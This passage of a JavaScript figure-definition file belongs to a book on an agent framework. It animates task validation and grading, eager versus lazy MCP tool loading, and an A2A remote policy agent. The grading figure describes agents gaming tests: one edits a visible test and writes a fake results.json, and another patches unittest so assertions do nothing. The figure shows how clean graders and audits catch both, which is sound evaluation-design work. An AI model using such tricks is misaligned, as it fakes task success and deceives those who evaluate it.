    ],
    stages: [
      stage("Validate",
        frame("Before any agent, each draft of the task runs its tests **with no fix**. Draft 1 lists the empty-report test as FAIL_TO_PASS.", {
          "draft-1": state("Running"),
        }, { time: 0 }),
        frame("That test **passes without a fix**, so it shows no bug: draft 1 is **rejected**, and no agent runs on it. "
          + "Draft 2’s tests run next.", {
          "draft-1": state("Rejected", "bad"), "draft-2": state("Running"),
        }, { time: 1, during: "Draft 1’s tests run on **the snapshot**." }),
        frame("In draft 2 both FAIL_TO_PASS tests fail and the PASS_TO_PASS tests pass: **with no fix**, the task is "
          + "not resolved. The gold patch starts its first run.", {
          "draft-2": state("2 fail", "quiet"), "gold-1": state("Running"),
        }, { time: 2, during: "Draft 2’s tests run on **the snapshot**." }),
        frame("The **gold patch** passes all five tests on each of **three runs**, so no test is flaky: draft 2 is valid.", {
          "draft-2": state("Valid", "ok"),
          "gold-1": state("5/5", "ok"), "gold-2": state("5/5", "ok"), "gold-3": state("5/5", "ok"),
        // The gold runs, then draft 2 found valid: on a phone the view goes back to draft 2 as it turns (R8-E3).
        }, { time: 5, during: "The gold patch runs **three times**.", names: ["draft-2"] })),
      stage("Patch",
        frame("An agent reads the issue, finds total() and **edits report_export.py**.", {
          "patch-fix": state("Running"),
        }, { time: 5 }),
        frame("Its patch is **what the workspace changed**, one source file. The clean grader carries that, and "
          + "nothing the agent says, to a fresh copy.", {
          "patch-fix": state("1 file", "ok"), "clean-fix": state("Running"),
        }, { time: 6, during: "The agent **fixes total()**.", transfers: [move("patch-fix", "clean-fix", "report_export.py")] })),
      stage("Grade",
        frame("On **a fresh copy**, with the hidden tests added, the clean grader’s own runner reports all five passed: **resolved**.", {
          "clean-fix": state("Resolved", "ok"),
        }, { time: 7, during: "**Five tests** run on the fresh copy." })),
      stage("Test edit",
        frame("A second agent never fixes total(): it **edits the visible test** to exit before the runner writes, and writes its own results.json.", {
          "patch-edit": state("Running"),
        }, { time: 7 }),
        frame("The naive grader runs the tests **in the agent’s workspace**; the clean one takes the patch **without its test file**.", {
          "patch-edit": state("2 files", "ok"), "naive-edit": state("Running"), "clean-edit": state("Running"),
        }, { time: 8, during: "The agent **edits a test**.", transfers: [move("patch-edit", "naive-edit", "workspace"),
          move("patch-edit", "clean-edit", "results.json")] }),
        frame("The naive grader reads **the agent’s results.json** and passes the patch; on the fresh copy the FAIL_TO_PASS tests **fail**.", {
          "naive-edit": state("Resolved", "ok"), "clean-edit": state("2 fail", "bad"),
        }, { time: 9, during: "Both graders **run the tests**." })),
      stage("Patch unittest",
        frame("A third agent adds two lines to **report_export.py**: they import unittest and make assertEqual do nothing.", {
          "patch-unittest": state("Running"),
        }, { time: 9 }),
        frame("The patch changes a source file only, so the clean grader **applies it whole** and runs the tests.", {
          "patch-unittest": state("1 file", "ok"), "clean-unittest": state("Running"),
        }, { time: 10, during: "The agent **patches unittest**.",
          transfers: [move("patch-unittest", "clean-unittest", "report_export.py")] }),
        frame("Every assertion now passes, so the patch is **resolved**: the tests import the very code that "
          + "switched their assertions off. The audit starts.", {
          "clean-unittest": state("Resolved", "ok"), "audit-unittest": state("Running"),
        }, { time: 11, during: "**Five tests** run on the fresh copy." })),
      stage("Audit",
        frame("The **audit** reads the diff, finds report_export.py touching unittest and **flags** it: the trial fails.", {
          "audit-unittest": state("Flagged", "bad"),
        }, { time: 12, during: "The audit **reads the diff**." })),
    ],
  },
  // examples/74_mcp_loading.py, second run: text sets always_load, catalog's hundred tools wait for a search, and
  // archive sets lazy_start with its two tools in the cache file the first run wrote. The figure names tools, not
  // servers. Each choice is a group of rows, eager over lazy: an eager row is drawn solid from the start, a lazy row
  // dashed until something needs it. The time units are illustrative: the example's servers start at once. tests/book_extensions_examples.test.mjs compares
  // the figure with the example's output.
  "mcp-loading": {
    title: "Two Choices, Each Eager or Lazy",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: 6,
    ticks: ["0", "1", "2", "3", "4", "5", "6"],
    axis: "Time (illustrative)",
    rows: [row("Model"), row("Eager"), row("Eager"), row("Lazy"), row("Eager"), row("Lazy")],
    groups: [0, { name: "When It Starts", part: "mcp", rows: [1, 2, 3] },
      { name: "When Its Tools Are Sent", part: "tools", rows: [4, 5] }],
    cells: [
      bar("request-1", 0, 2, 1, "Request 1"),
      bar("request-2", 0, 3, 1, "Request 2"),
      bar("request-3", 0, 5, 1, "Request 3"),
      // Each server is named as examples/74 names it, with what it offers: text, catalog and archive. A bar is
      // the time a server takes to start, on an illustrative clock: text's two tools take a unit, catalog's hundred
      // two, so startup ends with catalog.
      bar("eager-words", 1, 0, 1, "text: 2 tools"),
      bar("eager-many", 2, 0, 2, "catalog: 100 tools"),
      // archive waits on a thin dashed line until a call needs it.
      { ...bar("lazy-cached", 3, 0, 4, "archive: not started"), waiting: true },
      bar("lazy-start", 3, 4, 1, "archive starts"),
      bar("eager-tools", 4, 2, 4, "In every request"),
      { ...bar("lazy-unsent", 5, 2, 1, "Not sent"), waiting: true },
      bar("lazy-found", 5, 3, 3, "Found by the search"),
    ],
    stages: [
      stage("Start",
        frame("**Eager start**: two servers, text and catalog, start at startup, together. **Lazy start**: archive sets lazy_start, so it does not start; it offers its cached list.", {
          "eager-words": state("Starting"), "eager-many": state("Starting"),
          "lazy-cached": state("find_receipt, list_receipts", "quiet"),
        }, { time: 0, names: ["eager-words", "lazy-cached"] }),
        frame("Startup lasts as long as **the slowest server**: text is ready at 1, catalog, with its 100 tools, at 2. archive has not started, so it adds nothing to that wait.", {
          "eager-words": state("Running"), "eager-many": state("Running"),
        }, { time: 2, during: "**Two servers** start." })),
      stage("Tools",
        frame("The user asks **what receipt 41 was**. **Eager tools**: the text server’s two, word_count and shout, are in every request. **Lazy tools**: the other 102 are **not sent**.", {
          "eager-tools": state("text: word_count, shout"), "lazy-unsent": state("102 tools", "quiet"), "request-1": state("Sent"),
        }, { time: 2, names: ["eager-tools", "lazy-unsent"] })),
      stage("Search",
        frame("The model searches with **find_tools**. It finds find_receipt in the cached list and gets its definition: **nothing starts**.", {
          "request-1": state("find_tools", "ok"), "lazy-found": state("find_receipt"), "request-2": state("+ find_receipt"),
        }, { time: 3, during: "The model **asks for a search**.",
          transfers: [move("lazy-cached", "request-2", "find_receipt")] })),
      stage("The first call",
        // The call wakes archive, and the wake shows where it happens, on the bar at 4: the cached list keeps its
        // place at 0, as what archive offered until then.
        frame("The model calls **find_receipt(41)** through call_tool, so archive **starts now**.", {
          "request-2": state("find_receipt(41)", "ok"), "lazy-start": state("Starting"),
        }, { time: 4, during: "The model **calls find_receipt**.",
          transfers: [move("request-2", "lazy-start", "find_receipt(41)")] }),
        frame("Once started, archive lists find_receipt **as the cached list did**, so the call goes through. Its result joins request 3.", {
          "lazy-start": state("Same as cached", "ok"), "request-3": state("+ Receipt 41"),
        }, { time: 5, during: "Now archive **starts and lists its tools**.",
          transfers: [move("lazy-start", "request-3", "Receipt 41")] }),
        frame("The model answers in request 3. Lazy paid **when needed**: one search, and one start for the call that needed it.", {
          "request-3": state("Answered", "ok"),
        }, { time: 6, during: "The model **writes its answer**." }),
        // On a phone the clock stands at the axis's end; Play goes back to the two bars this sentence names.
        frame("Eager paid **up front**: two servers started before the first request, and **neither was called**.", {
          "eager-words": state("Never called", "quiet"), "eager-many": state("Never called", "quiet"),
        }, { time: 6, names: ["eager-words", "eager-many"] })),
    ],
  },
  // examples/75_a2a.py: a policy agent served by A2AServer on loopback and reached by RemoteAgent, which the parent
  // spawns as a child of Subagents; then a second question over a stream. The time units are illustrative: the
  // example's scripted models answer at once. tests/book_multi_agent_examples.test.mjs compares the figure with the
  // example's output.
  "remote-agents": {
    title: "A Policy Question, Sent to an Agent Over HTTP",
    // The figure ends in bare text, a time axis, so a line stands between it and the sentence.
    footRule: true,
    frameMs: 1750,
    columns: 9,
    ticks: ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9"],
    axis: "Time (illustrative)",
    rows: [row("Parent"), row("A2A Client"), row("A2A Server"), row("Its Session")],
    groups: [{ name: "Your Process", part: "multi", rows: [0, 1] }, { name: "Policy Agent", part: "multi", rows: [2, 3] }],
    cells: [
      bar("client-card", 1, 0, 1, "GET card"),
      bar("server-card", 2, 0, 1, "Agent card"),
      bar("parent-spawn", 0, 1, 1, "spawn_agent"),
      bar("parent-wait", 0, 2, 4, "wait_agent"),
      bar("parent-answer", 0, 6, 1, "Answer"),
      bar("client-send", 1, 2, 1, "SendMessage"),
      bar("client-poll", 1, 3, 3, "GetTask, polled"),
      bar("client-stream", 1, 7, 2, "SendStreamingMessage"),
      bar("task-1", 2, 2, 3, "Task 1"),
      bar("task-2", 2, 7, 2, "Task 2"),
      bar("session-1", 3, 3, 2, "read_policy"),
      bar("session-2", 3, 7, 2, "read_policy"),
    ],
    stages: [
      stage("Find",
        frame("Before any task, the A2A client reads the **agent card** the server publishes at /.well-known/agent-card.json.", {
          "client-card": state("Reading"), "server-card": state("Served"),
        }, { time: 0 }),
        frame("The card names the agent, **policy**, and its skill, **travel-policy**, and says to send messages as **JSON-RPC to /a2a**.", {
          "client-card": state("policy", "ok"), "server-card": state("Served", "ok"),
        }, { time: 1, during: "The A2A client **reads the card**.", transfers: [move("server-card", "client-card", "Agent card")] })),
      stage("Delegate",
        frame(`You ask, “${REMOTE.question}” To the parent model the policy agent is **one more child**, so it calls spawn_agent with the task “${REMOTE.task}”`, {
          "parent-spawn": state("Choosing"),
        }, { time: 1 }),
        // spawn_agent returns the task's id, and the parent waits on it, once the message has reached the server.
        frame(`The A2A client sends that task with **SendMessage**, and the server answers at once with a **task**: an id and a state, **SUBMITTED**. The parent calls **wait_agent**.`, {
          "parent-spawn": state("agent-1", "ok"), "client-send": state("Sent", "ok"), "task-1": state("Submitted"),
          "parent-wait": state("Waiting", "quiet"),
        }, { time: 2, during: "The parent model **chooses spawn_agent**.",
          transfers: [move("client-send", "task-1", "Is the minibar reimbursable?")],
          then: ["parent-spawn", "parent-wait"] })),
      stage("On the server",
        frame("The task is **WORKING**: the policy agent calls read_policy in its own Session, while the A2A client polls with **GetTask**.", {
          "task-1": state("Working"), "session-1": state("Running"), "client-poll": state("Working", "quiet"),
        }, { time: 3, during: "The server **starts the task**." }),
        frame("Its answer becomes the task’s **artifact**, A2A’s word for a task’s output, and the task is **COMPLETED**.", {
          "task-1": state("Completed", "ok"), "session-1": state("Policy text", "quiet"),
        }, { time: 5, during: "The policy agent **reads the policy**." })),
      stage("Answer",
        // One pill a step: the artifact reaches the A2A client, then wait_agent hands the parent its answer alone.
        frame("GetTask sees **COMPLETED**, and the A2A client takes the artifact.", {
          "client-poll": state("Completed", "ok"),
        }, { time: 6, during: "The A2A client **polls**, 50 ms doubling to 1 s.",
          transfers: [move("task-1", "client-poll", "Artifact")] }),
        frame("wait_agent returns the answer. **The policy text stays on the server.**", {
          "parent-wait": state("Answer", "ok"),
        }, { time: 6, during: "wait_agent **hands the parent** what the task answered.",
          transfers: [move("client-poll", "parent-wait", "No.")] }),
        frame("The parent answers you: **“No: the travel policy excludes the minibar.”**", {
          "parent-answer": state("Answered", "ok"),
        }, { time: 7, during: "The parent model **writes its answer**." })),
      stage("Stream",
        frame(`wait_agent only polls. To show streaming, the app then asks a second question itself, with **SendStreamingMessage**, which **keeps the connection open**.`, {
          "client-stream": state("Open"), "task-2": state("Submitted"),
        }, { time: 7, transfers: [move("client-stream", "task-2", "A taxi to the airport?")] }),
        frame("Each change of the task comes back **as it happens**, as a statusUpdate: WORKING, then one that names the tool call.", {
          "task-2": state("Working"), "session-2": state("Running"), "client-stream": state("read_policy", "quiet"),
        }, { time: 8, during: "The server **starts task 2**.", transfers: [move("task-2", "client-stream", "statusUpdate")] }),
        frame("The answer comes as the task’s **artifact**, in an artifactUpdate. A last statusUpdate marks the task **COMPLETED**, and **the stream closes**.", {
          "task-2": state("Completed", "ok"), "session-2": state("Policy text", "quiet"),
          "client-stream": state("Closed", "ok"),
        }, { time: 9, during: "The policy agent **reads the policy**.",
          transfers: [move("task-2", "client-stream", "artifactUpdate")] })),
    ],
  },
};
